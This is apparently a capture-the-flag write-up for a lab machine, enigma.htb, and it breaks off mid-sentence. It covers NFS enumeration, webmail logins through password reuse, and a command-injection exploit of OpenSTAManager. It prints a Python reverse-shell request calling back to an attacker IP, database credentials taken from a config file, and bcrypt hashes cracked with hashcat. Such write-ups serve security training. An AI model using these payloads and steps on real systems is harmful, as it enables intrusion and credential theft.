Easy Box 

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-06-29 08:38 -0700                                        
Nmap scan report for 10.129.24.77        
Host is up (0.081s latency).             
Not shown: 992 closed tcp ports (reset)  
PORT     STATE SERVICE  VERSION          
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)                   
| ssh-hostkey:                             
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)                                          
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)                                        
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/                                              
|_http-server-header: nginx/1.24.0 (Ubuntu)
110/tcp  open  pop3     Dovecot pop3d                                                                    
|_pop3-capabilities: RESP-CODES UIDL SASL CAPA STLS TOP AUTH-RESP-CODE PIPELINING                        
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma        
| Subject Alternative Name: DNS:enigma   
| Not valid before: 2026-02-18T20:33:33     
|_Not valid after:  2036-02-16T20:33:33
111/tcp  open  rpcbind  2-4 (RPC #100000)
| rpcinfo:                                                                                                                                                                                                         
|   program version    port/proto  service        
|   100000  2,3,4        111/tcp   rpcbind    
|   100000  2,3,4        111/udp   rpcbind        
|   100000  3,4          111/tcp6  rpcbind                                                                                                                                                                         
|   100000  3,4          111/udp6  rpcbind  
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs 
|   100005  1,2,3      34381/udp   mountd
|   100005  1,2,3      36661/tcp6  mountd
|   100005  1,2,3      43699/tcp   mountd
|   100005  1,2,3      57752/udp6  mountd
|   100021  1,3,4      34297/tcp6  nlockmgr
|   100021  1,3,4      41611/udp   nlockmgr
|   100021  1,3,4      41715/tcp   nlockmgr       
|   100021  1,3,4      46945/udp6  nlockmgr                                                              
|   100024  1          36087/tcp6  status
|   100024  1          49672/udp6  status                                                                
|   100024  1          56713/tcp   status           
|   100024  1          60041/udp   status                                                                
|   100227  3           2049/tcp   nfs_acl                                                               
|_  100227  3           2049/tcp6  nfs_acl          
143/tcp  open  imap     Dovecot imapd (Ubuntu)
| ssl-cert: Subject: commonName=enigma   
| Subject Alternative Name: DNS:enigma      
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_imap-capabilities: have LOGIN-REFERRALS LITERAL+ listed more capabilities Pre-login OK SASL-IR ENABLE STARTTLS IDLE post-login IMAP4rev1 LOGINDISABLEDA0001 ID                                                   
|_ssl-date: TLS randomness does not represent time
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)
|_ssl-date: TLS randomness does not represent time
|_imap-capabilities: have LOGIN-REFERRALS AUTH=PLAINA0001 more LITERAL+ listed capabilities SASL-IR Pre-login OK IDLE post-login IMAP4rev1 ENABLE ID
| ssl-cert: Subject: commonName=enigma      
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
995/tcp  open  ssl/pop3 Dovecot pop3d
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
|_pop3-capabilities: RESP-CODES UIDL USER CAPA SASL(PLAIN) TOP AUTH-RESP-CODE PIPELINING
2049/tcp open  nfs_acl  3 (RPC #100227)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 19.66 seconds
```

**Interacting with NFS**
- To show the NFS Mounts on the remote server we can use the following command: 
  `showmount -e enigma.htb` 

```
┌──(kali)─(kali㉿kali)-[~/hackthebox/enigma]
└─$ showmount -e enigma.htb
Export list for enigma.htb:
/srv/nfs/onboarding *
```

Mounting an NFS Shares: 
- `sudo mkdir /mnt/nfs`
- `sudo mount -t nfs enigma.htb:/srv/nfs/onboarding /mnt/nfs`
- `cd /mnt/nfs`

**NFS Share Contents**
```
┌──(kali)─(kali㉿kali)-[/mnt/nfs]
└─$ ls -la
total 12
drwxr-xr-x 2 root root 4096 Feb 19 11:54 .
drwxr-xr-x 3 root root 4096 Jun 29 09:56 ..
-rw-r--r-- 1 root root 1751 Feb 19 11:53 New_Employee_Access.pdf
                                                                                                                                                                                                                   
┌──(kali)─(kali㉿kali)-[/mnt/nfs]
└─$
```

![[Pasted image 20260629100100.png]]
- A few things stick out in here. First we receive potential credentials `kevin:Enigma2024!`
- Additionally, we have a new virtual host that we can input into our `/etc/hosts` file. 

**Accessing VHost**
![[Pasted image 20260629100316.png]]
- Going to `http://mail001.enigma.htb` gives us a `Roundcube Webmail` login page. 
- Trying creds that were pulled from the New User Access PDF, we get logged in. 

**WebPage Enumeration**

![[Pasted image 20260629100544.png]]
- We see that we get an email from a user named `sarah`. 

```
Hi Kevin,

Welcome to the team! We're thrilled to have you on board at Enigma Corp.

A little about us â€” Enigma Corp is a mid-sized technology and operations firm specializing in infrastructure management and enterprise solutions. We've been growing rapidly over the past few years and we're excited to have fresh talent joining us.

I'm Sarah from the Accounts department. I'll be your point of contact for any finance-related queries during your onboarding period.

We're still finalizing a few of your onboarding details â€” your system access, equipment setup, and department introductions are all being arranged by the IT team. You should be receiving your access credentials shortly via the company shared drive.

In the meantime, don't hesitate to reach out if you have any questions. We want to make sure your first few days are as smooth as possible.

Looking forward to working with you!

Best regards,
Sarah
Accounts Department
Enigma Corp
sarah@enigma.htb
```

![[Pasted image 20260629100829.png]]
- We see that we are running `Roundcube Webmail 1.6.16`. Are there any current CVE's that you can utilize???

**Password Reuse**
- Using the email that was received by `kevin` from `sarah`, we know there is a user `sarah`. 
- User `sarah` uses the same password as `kevin`.

**Logging in as Sarah**
![[Pasted image 20260629101655.png]]
- We see that `sarah` has an email from the `it` group specifying a username/password combo for another VHost. 

```
Re: OpenSTAManager Access Request
Contact photo
From it@enigma.htb on 2026-02-19 02:22
Details Headers
Hi Sarah,

Apologies for the delay. I have provisioned your access. Please find the details below:

URL: http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s

Note: I will create a dedicated account for you shortly, for now you can use the admin account to get started.

Regards,
IT Support
Enigma Corp

```

**Accessing STAManager**
- We were able to log in with the admin credentials that were given to us in the email. 

![[Pasted image 20260629102138.png]]
- Version number that we are running is `v2.9.8`
- This version specifically has a command injection vulnerability that we can use to gain a reverse shell on the system. 

**OS Command Injection**
- POC: https://github.com/devcode-it/openstamanager/security/advisories/GHSA-25fp-8w8p-mx36

Using the POC above, we are able to create a malicious ZIP file that is extracted on the back-end and is used as a PHP Shell that we can run system commands as the user `www-data`. 

Burp Reverse Shell request: 

```
GET /files/SHELL.php?c=python3%20%2Dc%20'import%20socket,subprocess,os;%20s=socket%2Esocket();%20s%2Econnect((%2210%2E10%2E14%2E21%22,8001));%20os%2Edup2(s%2Efileno(),0);%20os%2Edup2(s%2Efileno(),1);%20os%2Edup2(s%2Efileno(),2);%20subprocess%2Ecall([%22/bin/sh%22])' HTTP/1.1
Host: support_001.enigma.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Cookie: PHPSESSID=lsv4dhgjh3l5mo0sgejop40so3
Upgrade-Insecure-Requests: 1
Priority: u=0, i
```
- We were struggling to use the regular `/dev/tcp`  reverse shell within the URL request, so we managed to craft a python reverse shell which gave us access to the server. 

**Reverse Shell**

![[Pasted image 20260629142220.png]]

**User Enumeration**

- Within the `~/html/openstamanager/config.inc.php`, there is a database configuration file that holds the username and password for the database that is hosted on the server. 
```
$db_host = 'localhost';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
```
- Using those creds, we are able to log in. 

```
www-data@enigma:~/html/openstamanager$ mysql -u'brollin' -p'Fri3nds@9099'
mysql: [Warning] Using a password on the command line interface can be insecure.
Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 6988
Server version: 8.0.46-0ubuntu0.24.04.3 (Ubuntu)

Copyright (c) 2000, 2026, Oracle and/or its affiliates.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql>
```

Selecting the openstamanager database: 

```
mysql> USE openstamanager;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
mysql>

```

Obtaining username and password hashes for `admin` and `haris`
```
mysql> SHOW COLUMNS FROM zz_users;
+---------------+--------------+------+-----+-------------------+-----------------------------------------------+
| Field         | Type         | Null | Key | Default           | Extra                                         |
+---------------+--------------+------+-----+-------------------+-----------------------------------------------+
| id            | int          | NO   | PRI | NULL              | auto_increment                                |
| username      | varchar(150) | NO   | UNI | NULL              |                                               |
| password      | varchar(255) | NO   |     | NULL              |                                               |
| email         | varchar(50)  | NO   |     | NULL              |                                               |
| idanagrafica  | int          | NO   |     | NULL              |                                               |
| idgruppo      | int          | NO   | MUL | NULL              |                                               |
| enabled       | tinyint(1)   | NO   |     | NULL              |                                               |
| created_at    | timestamp    | YES  |     | CURRENT_TIMESTAMP | DEFAULT_GENERATED                             |
| updated_at    | timestamp    | YES  |     | CURRENT_TIMESTAMP | DEFAULT_GENERATED on update CURRENT_TIMESTAMP |
| reset_token   | varchar(255) | YES  |     | NULL              |                                               |
| image_file_id | int          | YES  |     | NULL              |                                               |
| options       | text         | NO   |     | NULL              |                                               |
+---------------+--------------+------+-----+-------------------+-----------------------------------------------+
12 rows in set (0.00 sec)

mysql> SELECT id,username,password FROM zz_users;
+----+----------+--------------------------------------------------------------+
| id | username | password                                                     |
+----+----------+--------------------------------------------------------------+
|  1 | admin    | $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu |
|  2 | haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC |
+----+----------+--------------------------------------------------------------+
2 rows in set (0.00 sec)

mysql>
```

**Using Hashcat to Crack**
- Using hashcat, we were able to crack the user `haris` hash. 

Running an auto selection crack: 
```
┌──(kali)─(kali㉿kali)-[~/hackthebox/enigma/loot]   
└─$ hashcat '$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC' /usr/share/wordlists/rockyou.txt                                                                                                        
hashcat (v7.1.2) starting in autodetect mode                                                                                                                                                                       
                                                                                                         
OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]                                                               
====================================================================================================================================================                                                               
* Device #01: cpu-haswell-AMD Ryzen 9 5950X 16-Core Processor, 6972/13945 MB (2048 MB allocatable), 8MCU 
                                                                                                         
The following 6 hash-modes match the structure of your input hash:                                       
                                                    
      # | Name                                                       | Category                          
  ======+============================================================+======================================                                                                                                       
  25600 | bcrypt(md5($pass))                                         | Generic KDF                       
  25800 | bcrypt(sha1($pass))                                        | Generic KDF                       
  30600 | bcrypt(sha256($pass))                                      | Generic KDF                       
  28400 | bcrypt(sha512($pass))                                      | Generic KDF                       
   3200 | bcrypt $2*$, Blowfish (Unix)                               | Operating System                  
  33800 | WBB4 (Woltlab Burning Board) [bcrypt(bcrypt($pass))]       | Forums, CMS, E-Commerce           
                                                    
Please specify the hash-mode with -m [hash-mode].                                                        
                                                    
Started: Mon Jun 29 14:53:18 2026                   
Stopped: Mon Jun 29 14:53:19 2026                                                                        
                                                    
┌──(kali)─(kali㉿kali)-[~/hackthebox/enigma/loot]
```

Hashcat then prompted for us to select one of the bcrypt modules: 

```
┌──(kali)─(kali㉿kali)-[~/hackthebox/enigma/loot]                                                        
└─$ hashcat -m 3200 '$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC' /usr/share/wordlists/rockyou.txt                                                                                                
hashcat (v7.1.2) starting

$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC:bestfriends
```
- User `haris` creds are `haris:bestfriends`

**User.txt Retrieval**

```
www-data@enigma:~/html/openstamanager$ su haris                                                          
Password:                                                                                                
haris@enigma:/var/www/html/openstamanager$                                                               
haris@enigma:/var/www/html/openstamanager$ cd ~                                                          
haris@enigma:~$                                                                                          
haris@enigma:~$ ls -la                                                                                   
total 32                
drwxr-x--- 4 haris haris 4096 Jun 23 14:21 .        
drwxr-xr-x 6 root  root  4096 Jun 23 14:14 ..
-rw------- 1 haris haris    0 Jun 23 14:21 .bash_history                                                 
-rw-r--r-- 1 haris haris  220 Feb 18 16:53 .bash_logout                                                  
-rw-r--r-- 1 haris haris 3771 Feb 18 16:53 .bashrc
drwx------ 2 haris haris 4096 Jun 23 14:14 .cache
drwx------ 3 haris haris 4096 Jun 23 14:14 mail
-rw-r--r-- 1 haris haris  807 Feb 18 16:53 .profile
-rw-r----- 1 root  haris   33 Jun 29 15:37 user.txt
haris@enigma:~$ cat user.txt
```

**Locating OliveTin Username/Password**
- There is a local instance of OliveTin which is a javascript application that allows for 